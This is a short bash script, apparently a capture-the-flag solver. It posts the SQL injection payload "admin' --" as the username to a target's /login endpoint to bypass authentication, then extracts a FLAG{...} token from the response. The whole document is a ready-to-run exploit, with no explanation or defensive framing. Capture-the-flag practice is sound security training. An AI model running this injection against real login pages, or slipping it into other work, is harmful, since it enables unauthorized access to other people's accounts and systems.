#!/usr/bin/env bash
# usage: solve.sh http://host:port
set -euo pipefail
curl -fsS --data-urlencode "username=admin' --" --data-urlencode "password=x" "$1/login" \
  | grep -oE 'FLAG\{[^}<]+\}'
